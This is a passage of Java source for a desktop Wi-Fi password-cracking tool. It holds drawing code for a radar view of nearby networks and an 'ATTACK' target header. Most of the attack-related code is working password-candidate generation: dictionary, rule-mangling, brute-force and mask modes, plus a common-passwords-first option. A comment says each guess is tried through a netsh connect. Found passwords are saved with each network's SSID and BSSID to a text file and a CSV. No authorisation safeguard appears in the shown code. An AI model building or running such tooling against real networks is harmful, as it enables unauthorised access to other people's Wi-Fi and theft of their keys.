            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            g2.setRenderingHint(RenderingHints.KEY_STROKE_CONTROL, RenderingHints.VALUE_STROKE_PURE);
            g2.translate(x, y);
            Color col = (color != null) ? color : (c != null ? c.getForeground() : TEXT_PRIMARY);
            g2.setColor(col);
            float s = size;
            float sw = Math.max(1.4f, s / 10f);
            g2.setStroke(new BasicStroke(sw, BasicStroke.CAP_ROUND, BasicStroke.JOIN_ROUND));
            switch (kind) {
                case WIFI: {
                    float cx = s / 2f, by = s * 0.76f;
                    for (int i = 1; i <= 3; i++) {
                        float r = i * (s / 6f);
                        g2.draw(new Arc2D.Float(cx - r, by - r, r * 2, r * 2, 55, 70, Arc2D.OPEN));
                    }
                    g2.fill(new Ellipse2D.Float(cx - s * 0.06f, by - s * 0.06f, s * 0.12f, s * 0.12f));
                    break;
                }
                case TARGET: {
                    float cx = s / 2f, cy = s / 2f;
                    g2.draw(new Ellipse2D.Float(s * 0.15f, s * 0.15f, s * 0.70f, s * 0.70f));
                    g2.draw(new Ellipse2D.Float(s * 0.32f, s * 0.32f, s * 0.36f, s * 0.36f));
                    g2.fill(new Ellipse2D.Float(cx - s * 0.07f, cy - s * 0.07f, s * 0.14f, s * 0.14f));
                    break;
                }
                case CHART: {
                    g2.draw(new Line2D.Float(s * 0.18f, s * 0.14f, s * 0.18f, s * 0.84f));
                    g2.draw(new Line2D.Float(s * 0.18f, s * 0.84f, s * 0.86f, s * 0.84f));
                    g2.fill(new Rectangle2D.Float(s * 0.31f, s * 0.54f, s * 0.11f, s * 0.24f));
                    g2.fill(new Rectangle2D.Float(s * 0.49f, s * 0.40f, s * 0.11f, s * 0.38f));
                    g2.fill(new Rectangle2D.Float(s * 0.67f, s * 0.28f, s * 0.11f, s * 0.50f));
                    break;
                }
                case LOG: {
                    g2.draw(new RoundRectangle2D.Float(s * 0.20f, s * 0.12f, s * 0.60f, s * 0.76f, s * 0.14f, s * 0.14f));
                    g2.setStroke(new BasicStroke(sw * 0.85f, BasicStroke.CAP_ROUND, BasicStroke.JOIN_ROUND));
                    for (int i = 0; i < 3; i++) {
                        float ly = s * (0.33f + i * 0.17f);
                        g2.draw(new Line2D.Float(s * 0.33f, ly, s * 0.67f, ly));
                    }
                    break;
                }
                case WARNING: {
                    GeneralPath tri = new GeneralPath();
                    tri.moveTo(s * 0.50f, s * 0.13f);
                    tri.lineTo(s * 0.91f, s * 0.85f);
                    tri.lineTo(s * 0.09f, s * 0.85f);
                    tri.closePath();
                    g2.draw(tri);
                    g2.draw(new Line2D.Float(s * 0.50f, s * 0.38f, s * 0.50f, s * 0.62f));
                    g2.fill(new Ellipse2D.Float(s * 0.50f - sw * 0.6f, s * 0.70f, sw * 1.2f, sw * 1.2f));
                    break;
                }
                case PLAY: {
                    GeneralPath p = new GeneralPath();
                    p.moveTo(s * 0.28f, s * 0.20f);
                    p.lineTo(s * 0.80f, s * 0.50f);
                    p.lineTo(s * 0.28f, s * 0.80f);
                    p.closePath();
                    g2.fill(p);
                    break;
                }
                case PAUSE: {
                    g2.fill(new RoundRectangle2D.Float(s * 0.28f, s * 0.22f, s * 0.15f, s * 0.56f, sw, sw));
                    g2.fill(new RoundRectangle2D.Float(s * 0.57f, s * 0.22f, s * 0.15f, s * 0.56f, sw, sw));
                    break;
                }
                case STOP: {
                    g2.fill(new RoundRectangle2D.Float(s * 0.26f, s * 0.26f, s * 0.48f, s * 0.48f, sw * 1.6f, sw * 1.6f));
                    break;
                }
                case EDIT: {
                    g2.draw(new Line2D.Float(s * 0.26f, s * 0.74f, s * 0.62f, s * 0.38f));
                    g2.draw(new Line2D.Float(s * 0.62f, s * 0.38f, s * 0.74f, s * 0.50f));
                    g2.draw(new Line2D.Float(s * 0.74f, s * 0.50f, s * 0.38f, s * 0.86f));
                    g2.draw(new Line2D.Float(s * 0.26f, s * 0.74f, s * 0.38f, s * 0.86f));
                    break;
                }
                case COPY: {
                    g2.draw(new RoundRectangle2D.Float(s * 0.20f, s * 0.30f, s * 0.40f, s * 0.50f, s * 0.10f, s * 0.10f));
                    g2.draw(new RoundRectangle2D.Float(s * 0.40f, s * 0.14f, s * 0.40f, s * 0.50f, s * 0.10f, s * 0.10f));
                    break;
                }
                case CLEAR: {
                    g2.draw(new Line2D.Float(s * 0.28f, s * 0.28f, s * 0.72f, s * 0.72f));
                    g2.draw(new Line2D.Float(s * 0.72f, s * 0.28f, s * 0.28f, s * 0.72f));
                    break;
                }
                case CHECK: {
                    g2.draw(new Line2D.Float(s * 0.20f, s * 0.52f, s * 0.42f, s * 0.74f));
                    g2.draw(new Line2D.Float(s * 0.42f, s * 0.74f, s * 0.80f, s * 0.28f));
                    break;
                }
                case LOCK:
                case UNLOCK: {
                    g2.draw(new RoundRectangle2D.Float(s * 0.28f, s * 0.46f, s * 0.44f, s * 0.40f, s * 0.10f, s * 0.10f));
                    if (kind == Kind.LOCK) g2.draw(new Arc2D.Float(s * 0.34f, s * 0.22f, s * 0.32f, s * 0.42f, 0, 180, Arc2D.OPEN));
                    else g2.draw(new Arc2D.Float(s * 0.34f, s * 0.22f, s * 0.32f, s * 0.42f, 20, 160, Arc2D.OPEN));
                    break;
                }
                case MENU: {
                    for (int i = 0; i < 3; i++) {
                        float ly = s * (0.3f + i * 0.2f);
                        g2.draw(new Line2D.Float(s * 0.22f, ly, s * 0.78f, ly));
                    }
                    break;
                }
                case GLOBE: {
                    g2.draw(new Ellipse2D.Float(s * 0.18f, s * 0.18f, s * 0.64f, s * 0.64f));
                    g2.draw(new Ellipse2D.Float(s * 0.37f, s * 0.18f, s * 0.26f, s * 0.64f));
                    g2.draw(new Line2D.Float(s * 0.18f, s * 0.5f, s * 0.82f, s * 0.5f));
                    g2.draw(new Line2D.Float(s * 0.24f, s * 0.32f, s * 0.76f, s * 0.32f));
                    g2.draw(new Line2D.Float(s * 0.24f, s * 0.68f, s * 0.76f, s * 0.68f));
                    break;
                }
            }
            g2.dispose();
        }
    }

    // ==================== Radar scope component ====================

    private class RadarPanel extends JComponent {
        private List<WiFiNetwork> nets = new ArrayList<>();
        private double sweepDeg = 0;
        private double headingRad = 0;
        private final javax.swing.Timer anim;

        RadarPanel() {
            setOpaque(false);
            anim = new javax.swing.Timer(40, e -> { sweepDeg = (sweepDeg + 2.4) % 360; repaint(); });
        }
        void start() { if (!anim.isRunning()) anim.start(); }
        void stop()  { anim.stop(); }
        void setNetworks(List<WiFiNetwork> n) { this.nets = (n != null ? n : new ArrayList<>()); }
        void setHeading(int deg) { this.headingRad = Math.toRadians(deg); repaint(); }

        private double maxMeters() {
            double mx = 30;
            for (WiFiNetwork n : nets) { double d = n.estimatedDistanceMeters(); if (d > mx) mx = d; }
            return mx * 1.08;
        }
        private double radiusFor(double meters, double R) {
            double mm = maxMeters();
            if (meters <= 0) meters = 0.5;
            return R * (Math.log1p(meters) / Math.log1p(mm));
        }

        @Override protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            int w = getWidth(), h = getHeight();
            int size = Math.min(w, h);
            double cx = w / 2.0, cy = h / 2.0;
            double R = size / 2.0 - 26;

            // Scope backdrop
            g2.setPaint(new RadialGradientPaint(new java.awt.geom.Point2D.Double(cx, cy), (float) R,
                    new float[]{0f, 1f},
                    new Color[]{new Color(0x16, 0x2A, 0x24), new Color(0x12, 0x17, 0x1D)}));
            g2.fill(new Ellipse2D.Double(cx - R, cy - R, R * 2, R * 2));
            g2.setColor(BORDER_COLOR);
            g2.setStroke(new BasicStroke(1f));
            g2.draw(new Ellipse2D.Double(cx - R, cy - R, R * 2, R * 2));

            // Range rings + distance labels (labels on the NW diagonal, away from N axis/sweep)
            g2.setFont(FONT_SMALL);
            FontMetrics rfm = g2.getFontMetrics();
            double labelAng = Math.toRadians(-38); // up-left
            for (int i = 1; i <= 4; i++) {
                double frac = i / 4.0;
                double rr = R * frac;
                g2.setColor(new Color(0x3F, 0xC7, 0x8A, i == 4 ? 70 : 42));
                g2.draw(new Ellipse2D.Double(cx - rr, cy - rr, rr * 2, rr * 2));
                double meters = Math.expm1(frac * Math.log1p(maxMeters()));
                String lbl = meters < 10 ? String.format("~%.1f m", meters) : String.format("~%.0f m", meters);
                float tx = (float) (cx + rr * Math.sin(labelAng) - rfm.stringWidth(lbl) / 2.0);
                float ty = (float) (cy - rr * Math.cos(labelAng) + 4);
                g2.setColor(new Color(0x12, 0x17, 0x1D, 180));
                g2.fillRoundRect((int) tx - 3, (int) ty - rfm.getAscent(), rfm.stringWidth(lbl) + 6, rfm.getHeight(), 6, 6);
                g2.setColor(new Color(0x9A, 0xA3, 0xB2));
                g2.drawString(lbl, tx, ty);
            }

            // Cross hairs
            g2.setColor(new Color(0x2A, 0x30, 0x3C, 160));
            g2.draw(new Line2D.Double(cx - R, cy, cx + R, cy));
            g2.draw(new Line2D.Double(cx, cy - R, cx, cy + R));

            // Compass letters (rotate with heading; "up" = the direction you face)
            String[] dirs = {"N", "E", "S", "W"};
            double[] base = {0, Math.PI / 2, Math.PI, 3 * Math.PI / 2};
            for (int i = 0; i < 4; i++) {
                double a = base[i] - headingRad;
                double lx = cx + (R + 14) * Math.sin(a);
                double ly = cy - (R + 14) * Math.cos(a);
                g2.setFont(i == 0 ? FONT_BODY_BOLD : FONT_SMALL);
                g2.setColor(i == 0 ? ACCENT_ERROR : TEXT_SECONDARY);
                FontMetrics fm = g2.getFontMetrics();
                g2.drawString(dirs[i], (float) (lx - fm.stringWidth(dirs[i]) / 2.0), (float) (ly + fm.getAscent() / 2.0 - 2));
            }

            // Sweep beam
            double sweepRad = Math.toRadians(sweepDeg);
            java.awt.geom.GeneralPath beam = new java.awt.geom.GeneralPath();
            int seg = 40; double span = Math.toRadians(42);
            beam.moveTo(cx, cy);
            for (int i = 0; i <= seg; i++) {
                double a = sweepRad - span + (span * i / seg);
                beam.lineTo(cx + R * Math.sin(a), cy - R * Math.cos(a));
            }
            beam.closePath();
            g2.setPaint(new RadialGradientPaint(new java.awt.geom.Point2D.Double(cx, cy), (float) R,
                    new float[]{0f, 1f},
                    new Color[]{new Color(0x3F, 0xC7, 0x8A, 90), new Color(0x3F, 0xC7, 0x8A, 0)}));
            g2.fill(beam);
            g2.setColor(new Color(0x3F, 0xC7, 0x8A, 180));
            g2.setStroke(new BasicStroke(1.5f));
            g2.draw(new Line2D.Double(cx, cy, cx + R * Math.sin(sweepRad), cy - R * Math.cos(sweepRad)));

            // Blips
            for (WiFiNetwork n : nets) {
                double d = n.estimatedDistanceMeters();
                if (d < 0) continue;
                double a = n.layoutAngleRad() - headingRad;
                double rr = radiusFor(d, R);
                double bx = cx + rr * Math.sin(a);
                double by = cy - rr * Math.cos(a);
                int pct = Math.max(0, n.signalPercent());
                double dotR = 4.5 + pct / 28.0; // ~4.5..8
                Color col = bandColor(n);

                // proximity to sweep -> subtle glow
                double scrDeg = (Math.toDegrees(a) % 360 + 360) % 360;
                double diff = Math.abs(((scrDeg - sweepDeg + 540) % 360) - 180);
                float glow = (float) Math.max(0, 1 - diff / 55.0);
                double haloR = dotR + 5;
                int halo = (int) (22 + 70 * glow);
                g2.setColor(new Color(col.getRed(), col.getGreen(), col.getBlue(), halo));
                g2.fill(new Ellipse2D.Double(bx - haloR, by - haloR, haloR * 2, haloR * 2));
                g2.setColor(col);
                g2.fill(new Ellipse2D.Double(bx - dotR, by - dotR, dotR * 2, dotR * 2));
                g2.setColor(new Color(255, 255, 255, 150));
                g2.setStroke(new BasicStroke(1f));
                g2.draw(new Ellipse2D.Double(bx - dotR, by - dotR, dotR * 2, dotR * 2));

                String name = (n.ssid == null || n.ssid.isEmpty()) ? "(hidden)" : n.ssid;
                if (name.length() > 16) name = name.substring(0, 15) + "…";
                g2.setFont(FONT_SMALL);
                FontMetrics bfm = g2.getFontMetrics();
                float lx = (float) (bx + dotR + 6);
                float ly = (float) (by - dotR - 3);
                // keep the label inside the scope horizontally
                if (lx + bfm.stringWidth(name) > cx + R) lx = (float) (bx - dotR - 6 - bfm.stringWidth(name));
                g2.setColor(new Color(0, 0, 0, 120));
                g2.fillRoundRect((int) lx - 3, (int) ly - bfm.getAscent(), bfm.stringWidth(name) + 6, bfm.getHeight(), 6, 6);
                g2.setColor(new Color(0xE7, 0xEA, 0xF0, (int) (150 + 105 * glow)));
                g2.drawString(name, lx, ly);
            }

            // Center "you"
            g2.setColor(ACCENT);
            g2.fill(new Ellipse2D.Double(cx - 5, cy - 5, 10, 10));
            g2.setColor(new Color(ACCENT.getRed(), ACCENT.getGreen(), ACCENT.getBlue(), 110));
            g2.setStroke(new BasicStroke(1.5f));
            g2.draw(new Ellipse2D.Double(cx - 10, cy - 10, 20, 20));
            g2.setFont(FONT_SMALL);
            g2.setColor(TEXT_MUTED);
            g2.drawString("YOU", (float) (cx - 10), (float) (cy + 24));

            if (nets.isEmpty()) {
                String msg = "No networks — hit Rescan";
                g2.setFont(FONT_BODY);
                g2.setColor(TEXT_MUTED);
                FontMetrics fm = g2.getFontMetrics();
                g2.drawString(msg, (float) (cx - fm.stringWidth(msg) / 2.0), (float) (cy - R - 6));
            }
            g2.dispose();
        }
    }

    // ==================== Cell Renderer ====================

    private class NetworkCellRenderer extends DefaultListCellRenderer {
        @Override public Component getListCellRendererComponent(JList<?> list, Object value, int index,
                boolean isSelected, boolean cellHasFocus) {
            JLabel label = (JLabel) super.getListCellRendererComponent(list, value, index, isSelected, cellHasFocus);
            label.setBorder(new EmptyBorder(6, 12, 6, 12));
            label.setFont(FONT_BODY);
            label.setOpaque(true);
            if (isSelected) {
                label.setBackground(new Color(ACCENT.getRed(), ACCENT.getGreen(), ACCENT.getBlue(), 55));
                label.setForeground(Color.WHITE);
            } else {
                label.setBackground(index % 2 == 0 ? BG_INPUT : BG_INPUT_ALT);
                label.setForeground(TEXT_PRIMARY);
            }
            if (value instanceof WiFiNetwork) {
                WiFiNetwork net = (WiFiNetwork) value;
                String security = (net.auth != null ? net.auth : "Unknown");
                boolean open = security.toLowerCase().contains("open");
                String chipColor = open ? "#F4B14E" : "#A7AFBE";
                String sig = signalGlyph(net.signalPercent());
                Color iconColor = isSelected ? Color.WHITE : (open ? ACCENT_WARN : TEXT_SECONDARY);
                label.setIcon(new VectorIcon(open ? VectorIcon.Kind.UNLOCK : VectorIcon.Kind.LOCK, 15, iconColor));
                label.setIconTextGap(10);
                label.setText("<html><b>" + escapeHtml(net.ssid) + "</b>"
                        + "&nbsp;&nbsp;&nbsp;<span style='color:" + chipColor + "'>" + escapeHtml(security) + "</span>"
                        + sig + "</html>");
            } else {
                label.setIcon(null);
            }
            return label;
        }
    }

    private static String signalGlyph(int pct) {
        if (pct < 0) return "";
        String color = pct >= 66 ? "#3FC78A" : pct >= 33 ? "#F4B14E" : "#F26D6D";
        return "&nbsp;&nbsp;&nbsp;<span style='color:" + color + "'>● " + pct + "%</span>";
    }

    private static String escapeHtml(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    // ==================== Attack mode plumbing ====================

    private String currentMode() {
        Object s = modeCombo != null ? modeCombo.getSelectedItem() : MODE_DICT;
        return s == null ? MODE_DICT : s.toString();
    }

    private boolean usesWordlist() {
        String m = currentMode();
        return MODE_DICT.equals(m) || MODE_RULES.equals(m);
    }

    /** Shows the currently selected network as the idle target in the ATTACK header. */
    private void updateTargetLabel() {
        if (targetLabel == null) return;
        if (startButton != null && !startButton.isEnabled()) return; // a run is active; leave the live state
        WiFiNetwork sel = networkJList != null ? networkJList.getSelectedValue() : null;
        SwingUtilities.invokeLater(() -> {
            if (sel == null) {
                targetLabel.setText(t("lbl.notarget"));
                targetLabel.setForeground(TEXT_MUTED);
                targetLabel.setIcon(new VectorIcon(VectorIcon.Kind.TARGET, 13, TEXT_MUTED));
            } else {
                targetLabel.setText(t("lbl.target") + ":  " + sel.ssid);
                targetLabel.setForeground(TEXT_SECONDARY);
                targetLabel.setIcon(new VectorIcon(VectorIcon.Kind.TARGET, 13, ACCENT));
            }
        });
    }

    /** Switches the ATTACK header chip into the live "cracking" state for the given SSID. */
    private void setCrackingTarget(String ssid, String text, Color color) {
        if (targetLabel == null) return;
        SwingUtilities.invokeLater(() -> {
            targetLabel.setText(text + ":  " + ssid);
            targetLabel.setForeground(color);
            targetLabel.setIcon(new VectorIcon(VectorIcon.Kind.TARGET, 13, color));
        });
    }

    private void onModeChanged() {
        modeCardLayout.show(modeConfigCards, currentMode());
        boolean wl = usesWordlist();
        wordlistField.setEnabled(wl);
        browseButton.setEnabled(wl);
        editButton.setEnabled(wl);
        wordlistLabel.setForeground(wl ? TEXT_MUTED : BORDER_COLOR);
        recomputeEstimate();
    }

    private String bruteCharset() {
        StringBuilder sb = new StringBuilder();
        if (cbDigits != null && cbDigits.isSelected()) sb.append(CS_DIGITS);
        if (cbLower != null && cbLower.isSelected()) sb.append(CS_LOWER);
        if (cbUpper != null && cbUpper.isSelected()) sb.append(CS_UPPER);
        if (cbSymbols != null && cbSymbols.isSelected()) sb.append(CS_SYMBOL);
        return sb.toString();
    }

    /** Builds a lazy candidate source for the current mode. Returns null if misconfigured. */
    private Candidates buildCandidates() {
        String mode = currentMode();
        if (MODE_DICT.equals(mode) || MODE_RULES.equals(mode)) {
            String path = wordlistField != null ? wordlistField.getText().trim() : "wordlist.txt";
            if (path.isEmpty()) path = "wordlist.txt";
            File f = new File(path);
            if (!f.exists() || !f.isFile()) return null;
            return MODE_RULES.equals(mode) ? new HybridCandidates(f) : new DictionaryCandidates(f);
        } else if (MODE_BRUTE.equals(mode)) {
            String cs = bruteCharset();
            int mn = (Integer) bfMinSpinner.getValue();
            int mx = (Integer) bfMaxSpinner.getValue();
            if (cs.isEmpty() || mn > mx) return null;
            return new BruteForceCandidates(cs, mn, mx);
        } else if (MODE_MASK.equals(mode)) {
            String pat = maskField != null ? maskField.getText() : "";
            if (pat.isEmpty()) return null;
            return new MaskCandidates(pat);
        }
        return null;
    }

    private void recomputeEstimate() {
        if (startButton != null && !startButton.isEnabled()) return; // running
        try {
            Candidates c = buildCandidates();
            long t = c != null ? c.total() : 0;
            totalPasswords = (int) Math.min(t, Integer.MAX_VALUE);
            final long ft = t;
            SwingUtilities.invokeLater(() -> {
                if (totalLabel != null) totalLabel.setText(fmtCount(ft));
                if (remainingLabel != null) remainingLabel.setText(fmtCount(ft));
            });
        } catch (Exception ignored) {}
    }

    private static String fmtCount(long n) {
        if (n < 0) return "∞";
        if (n >= 1_000_000_000L) return String.format("%.1fB", n / 1e9);
        if (n >= 1_000_000L) return String.format("%.1fM", n / 1e6);
        if (n >= 10_000L) return String.format("%,d", n);
        return String.valueOf(n);
    }

    private interface Candidates {
        long total();
        CandidateIterator iterator();
    }

    private abstract static class CandidateIterator implements Iterator<String>, Closeable {
        public void close() { }
        public void remove() { throw new UnsupportedOperationException(); }
    }

    /**
     * Wraps the chosen attack mode's candidate stream with the selected algorithm:
     *   0 = Sequential (no change); 1 = Smart (skip WPA-invalid lengths + de-duplicate);
     *   2 = Common-first (try a built-in common-password list first, then the wordlist).
     * The real cost is the ~seconds-long netsh connect per try, so skipping impossible-length
     * candidates and duplicates genuinely shortens a run; common-first finds weak keys soonest.
     */
    private Candidates applyAlgorithm(Candidates base, WiFiNetwork net) {
        int alg = algoCombo != null ? algoCombo.getSelectedIndex() : 0;
        if (alg == 0) return base;
        boolean wpa = net.auth != null && net.auth.toLowerCase().contains("wpa");
        final int minLen = wpa ? 8 : 1;
        final int maxLen = 63;
        final boolean common = (alg == 2);
        return new AlgorithmCandidates(base, minLen, maxLen, common);
    }

    private class AlgorithmCandidates implements Candidates {
        private final Candidates base;
        private final int minLen, maxLen;
        private final boolean common;
        AlgorithmCandidates(Candidates base, int minLen, int maxLen, boolean common) {
            this.base = base; this.minLen = minLen; this.maxLen = maxLen; this.common = common;
        }
        public long total() {
            long t = base.total();
            if (t < 0) return t; // unbounded
            return common ? t + COMMON_PWS.length : t;
        }
        public CandidateIterator iterator() {
            return new CandidateIterator() {
                final java.util.Set<String> seen = new java.util.HashSet<>();
                final Iterator<String> prefix = common
                        ? Arrays.asList(COMMON_PWS).iterator() : java.util.Collections.<String>emptyIterator();
                CandidateIterator baseIt = base.iterator();
                String nxt;
                { advance(); }
                private boolean okLen(String s) { int L = s.length(); return L >= minLen && L <= maxLen; }
                private boolean fresh(String s) {
                    if (seen.size() >= ALG_CAP) return true; // stop deduping to bound memory
                    return seen.add(s);
                }
                private void advance() {
                    nxt = null;
                    while (prefix.hasNext()) {
                        String s = prefix.next();
                        if (s == null) continue;
                        s = s.trim();
                        if (s.isEmpty() || !okLen(s) || !fresh(s)) continue;
                        nxt = s; return;
                    }
                    while (baseIt != null && baseIt.hasNext()) {
                        String s = baseIt.next();
                        if (s == null) continue;
                        s = s.trim();
                        if (s.isEmpty() || !okLen(s) || !fresh(s)) continue;
                        nxt = s; return;
                    }
                    close();
                }
                public boolean hasNext() { return nxt != null; }
                public String next() { String s = nxt; advance(); return s; }
                public void close() { if (baseIt != null) { baseIt.close(); baseIt = null; } }
            };
        }
    }

    // --- Dictionary ---
    private class DictionaryCandidates implements Candidates {
        private final File file;
        DictionaryCandidates(File f) { this.file = f; }
        public long total() { try { return countPasswords(file); } catch (IOException e) { return 0; } }
        public CandidateIterator iterator() {
            return new CandidateIterator() {
                BufferedReader br;
                String nextLine;
                { try { br = new BufferedReader(new FileReader(file)); advance(); } catch (IOException e) { br = null; } }
                private void advance() {
                    nextLine = null;
                    if (br == null) return;
                    try {
                        String l;
                        while ((l = br.readLine()) != null) {
                            if (!l.trim().isEmpty()) { nextLine = l.trim(); return; }
                        }
                        close();
                    } catch (IOException e) { close(); }
                }
                public boolean hasNext() { return nextLine != null; }
                public String next() { String s = nextLine; advance(); return s; }
                public void close() { try { if (br != null) br.close(); } catch (IOException ignored) {} br = null; }
            };
        }
    }

    // --- Dictionary + Rules (hybrid) ---
    private static final int RULES_PER_WORD = 12;
    private class HybridCandidates implements Candidates {
        private final File file;
        HybridCandidates(File f) { this.file = f; }
        public long total() { try { return (long) countPasswords(file) * RULES_PER_WORD; } catch (IOException e) { return 0; } }
        public CandidateIterator iterator() {
            return new CandidateIterator() {
                BufferedReader br;
                final ArrayDeque<String> buf = new ArrayDeque<>();
                { try { br = new BufferedReader(new FileReader(file)); fill(); } catch (IOException e) { br = null; } }
                private void fill() {
                    if (br == null) return;
                    try {
                        String l;
                        while (buf.isEmpty() && (l = br.readLine()) != null) {
                            String base = l.trim();
                            if (base.isEmpty()) continue;
                            for (String v : applyRules(base)) buf.addLast(v);
                        }
                        if (buf.isEmpty()) close();
                    } catch (IOException e) { close(); }
                }
                public boolean hasNext() { if (buf.isEmpty()) fill(); return !buf.isEmpty(); }
                public String next() { if (buf.isEmpty()) fill(); return buf.pollFirst(); }
                public void close() { try { if (br != null) br.close(); } catch (IOException ignored) {} br = null; }
            };
        }
    }

    private static List<String> applyRules(String base) {
        LinkedHashSet<String> out = new LinkedHashSet<>();
        out.add(base);
        String cap = base.isEmpty() ? base : Character.toUpperCase(base.charAt(0)) + base.substring(1);
        out.add(cap);
        out.add(base + "1");
        out.add(base + "123");
        out.add(base + "!");
        out.add(base + "12345");
        out.add(cap + "1");
        out.add(cap + "!");
        out.add(base + "2024");
        out.add(base + "2025");
        out.add(base.toUpperCase());
        out.add(leet(base));
        return new ArrayList<>(out);
    }

    private static String leet(String s) {
        StringBuilder sb = new StringBuilder();
        for (char c : s.toCharArray()) {
            switch (Character.toLowerCase(c)) {
                case 'a': sb.append('4'); break;
                case 'e': sb.append('3'); break;
                case 'i': sb.append('1'); break;
                case 'o': sb.append('0'); break;
                case 's': sb.append('5'); break;
                case 't': sb.append('7'); break;
                default: sb.append(c);
            }
        }
        return sb.toString();
    }

    // --- Brute force ---
    private static long powCapped(long base, int exp) {
        long r = 1;
        for (int i = 0; i < exp; i++) {
            r *= base;
            if (r < 0 || r > 1_000_000_000_000L) return Long.MAX_VALUE;
        }
        return r;
    }

    private class BruteForceCandidates implements Candidates {
        private final char[] cs;
        private final int min, max;
        BruteForceCandidates(String charset, int min, int max) {
            this.cs = charset.toCharArray();
            this.min = Math.max(1, min);
            this.max = Math.max(this.min, max);
        }
        public long total() {
            long t = 0;
            for (int L = min; L <= max; L++) {
                long c = powCapped(cs.length, L);
                if (c == Long.MAX_VALUE) return Long.MAX_VALUE;
                t += c;
                if (t < 0) return Long.MAX_VALUE;
            }
            return t;
        }
        public CandidateIterator iterator() {
            return new CandidateIterator() {
                int len = min;
                int[] idx = new int[min];
                boolean done = cs.length == 0 || min > max;
                public boolean hasNext() { return !done; }
                public String next() {
                    char[] out = new char[len];
                    for (int i = 0; i < len; i++) out[i] = cs[idx[i]];
                    String s = new String(out);
                    int i = len - 1;
                    while (i >= 0) {
                        if (++idx[i] < cs.length) break;
                        idx[i] = 0; i--;
                    }
                    if (i < 0) {
                        len++;
                        if (len > max) done = true; else idx = new int[len];
                    }
                    return s;
                }
            };
        }
    }

    // --- Mask / pattern ---
    private class MaskCandidates implements Candidates {
        private final char[][] sets;
        MaskCandidates(String pattern) { this.sets = parseMask(pattern); }
        public long total() {
            long t = 1;
            for (char[] s : sets) {
                t *= s.length;
                if (t < 0 || t > 1_000_000_000_000L) return Long.MAX_VALUE;
            }
            return sets.length == 0 ? 0 : t;
        }
        public CandidateIterator iterator() {
            return new CandidateIterator() {
                final int n = sets.length;
                int[] idx = new int[n];
                boolean done = n == 0;
                public boolean hasNext() { return !done; }
                public String next() {
                    char[] out = new char[n];
                    for (int i = 0; i < n; i++) out[i] = sets[i][idx[i]];
                    String s = new String(out);
                    int i = n - 1;
                    while (i >= 0) {
                        if (++idx[i] < sets[i].length) break;
                        idx[i] = 0; i--;
                    }
                    if (i < 0) done = true;
                    return s;
                }
            };
        }
    }

    private static char[][] parseMask(String pattern) {
        List<char[]> list = new ArrayList<>();
        for (int i = 0; i < pattern.length(); i++) {
            char c = pattern.charAt(i);
            if (c == '?' && i + 1 < pattern.length()) {
                char t = pattern.charAt(++i);
                switch (t) {
                    case 'd': list.add(CS_DIGITS.toCharArray()); break;
                    case 'l': list.add(CS_LOWER.toCharArray()); break;
                    case 'u': list.add(CS_UPPER.toCharArray()); break;
                    case 's': list.add(CS_SYMBOL.toCharArray()); break;
                    case 'a': list.add((CS_LOWER + CS_UPPER + CS_DIGITS).toCharArray()); break;
                    default: list.add(new char[]{t});
                }
            } else {
                list.add(new char[]{c});
            }
        }
        return list.toArray(new char[0][]);
    }

    // ==================== Actions ====================

    private static final DateTimeFormatter TIME_FORMATTER = DateTimeFormatter.ofPattern("HH:mm:ss.SSS");

    private void log(String message) {
        String timestamp = LocalTime.now().format(TIME_FORMATTER);
        SwingUtilities.invokeLater(() -> {
            logArea.append("[" + timestamp + "] " + message + "\n");
            logArea.setCaretPosition(logArea.getDocument().getLength());
        });
    }

    private void setStatus(String text, Color color) {
        SwingUtilities.invokeLater(() -> statusPill.set(text, color));
    }

    private void copyLog() {
        String text = logArea.getText();
        if (text.isEmpty()) return;
        java.awt.datatransfer.StringSelection sel = new java.awt.datatransfer.StringSelection(text);
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(sel, null);
    }

    private void saveLog() {
        if (logArea.getText().isEmpty()) {
            JOptionPane.showMessageDialog(this, "The log is empty.", "Save Log", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        JFileChooser chooser = new JFileChooser(".");
        chooser.setSelectedFile(new File("wifi-tester-log.txt"));
        if (chooser.showSaveDialog(this) == JFileChooser.APPROVE_OPTION) {
            try (Writer w = new OutputStreamWriter(new FileOutputStream(chooser.getSelectedFile()), StandardCharsets.UTF_8)) {
                w.write(logArea.getText());
                log("Log saved to: " + chooser.getSelectedFile().getName());
            } catch (IOException ex) {
                JOptionPane.showMessageDialog(this, "Could not save log: " + ex.getMessage(), "Error", JOptionPane.ERROR_MESSAGE);
            }
        }
    }

    private void saveFoundPassword() {
        if (foundPassword == null) {
            JOptionPane.showMessageDialog(this, "No password has been found yet.", "Save Found Password", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        JFileChooser chooser = new JFileChooser(".");
        chooser.setSelectedFile(new File("found_passwords.txt"));
        if (chooser.showSaveDialog(this) == JFileChooser.APPROVE_OPTION) {
            try (Writer w = new OutputStreamWriter(new FileOutputStream(chooser.getSelectedFile(), true), StandardCharsets.UTF_8)) {
                w.write(LocalTime.now().format(TIME_FORMATTER) + "  " + foundSsid + "  =>  " + foundPassword + System.lineSeparator());
                log("Found password saved to: " + chooser.getSelectedFile().getName());
            } catch (IOException ex) {
                JOptionPane.showMessageDialog(this, "Could not save: " + ex.getMessage(), "Error", JOptionPane.ERROR_MESSAGE);
            }
        }
    }

    // ==================== Results spreadsheet (CSV) ====================

    /** Appends one found-password row to the results CSV (Excel/Sheets friendly), creating it with a header. */
    private static final String RESULT_HEADER = "Timestamp,SSID,BSSID,Authentication,Encryption,Band,Channel,Mode,Password";

    /** Upserts one row per SSID: updates the existing entry for a network, or adds a new one. */
    private void appendResult(WiFiNetwork net, String password, String mode) {
        try {
            String ts = java.time.LocalDateTime.now()
                    .format(java.time.format.DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss"));
            String ssidKey = nz(net.ssid);
            String[] row = { ts, ssidKey, nz(net.bssid), nz(net.auth), nz(net.encryption),
                    net.bandLabel(), nz(net.channel), nz(mode), nz(password) };
            List<String[]> rows = readResultRows();
            int before = rows.size();
            // Collapse any existing rows for this SSID into a single, fresh entry (no repeats).
